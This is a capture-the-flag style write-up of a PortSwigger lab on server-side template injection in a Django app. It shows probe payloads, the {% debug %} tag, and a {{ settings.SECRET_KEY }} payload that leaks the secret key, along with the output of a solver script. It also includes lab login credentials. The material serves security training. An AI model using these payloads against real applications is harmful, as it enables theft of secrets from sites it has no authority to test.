# Lab: Server-side template injection with information disclosure via user-supplied objects

### Instructions

This lab is vulnerable to server-side template injection due to the way an object is being passed into the template. This vulnerability can be exploited to access sensitive data.

To solve the lab, steal and submit the framework's secret key.

You can log in to your own account using the following credentials: `content-manager:C0nt3ntM4n4g3r`

### Solution

Logging in with the provided credentials we can click on an item in the shop and see an "Edit Template" feature.

Here we see:

```
<p>Hurry! Only {{product.stock}} left of {{product.name}} at {{product.price}}.</p>
```

Trying a simple SSTI give us a verbose error message:

`{{7*7}}`

```
Traceback (most recent call last): File "<string>", line 11, in <module> File "/usr/local/lib/python2.7/dist-packages/django/template/base.py", line 191, in __init__ self.nodelist = self.compile_nodelist() File "/usr/local/lib/python2.7/dist-packages/django/template/base.py", line 230, in compile_nodelist return parser.parse() File "/usr/local/lib/python2.7/dist-packages/django/template/base.py", line 486, in parse raise self.error(token, e) django.template.exceptions.TemplateSyntaxError: Could not parse the remainder: '*7' from '7*7'
```

Ok so we know this is a Django app running.

We can use the debug payload to look closer at context variables:

```
{% debug %}
```

But this doesn't reveal much of interest.

Continuing with python payloads we can search specifically for the `SECRET_KEY` variable:

```
{{ settings.SECRET_KEY }}
```

Which when saved reveals the answer: `ly8exe8fv8xffo38akkmwl2wao3z9s70.`

This can be submitted to solve the lab.

### Python Solution

See `ssti_04.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Server-Side_Template_Injection/SSTI_04_server-side_template_injection_with_information_disclosure_via_user-supplied_objects]
└─$ python ssti_04.py https://0ae0006d0390041180ff62e1005f003b.web-security-academy.net/
[*] Performing SSTI to retrieve secret key
[+] Payload is: {{ settings.SECRET_KEY }}
[+] Secret key: rm5aekmsse6qzxlpn8dz1xniqp2z3lk9
[+] Lab solved!
```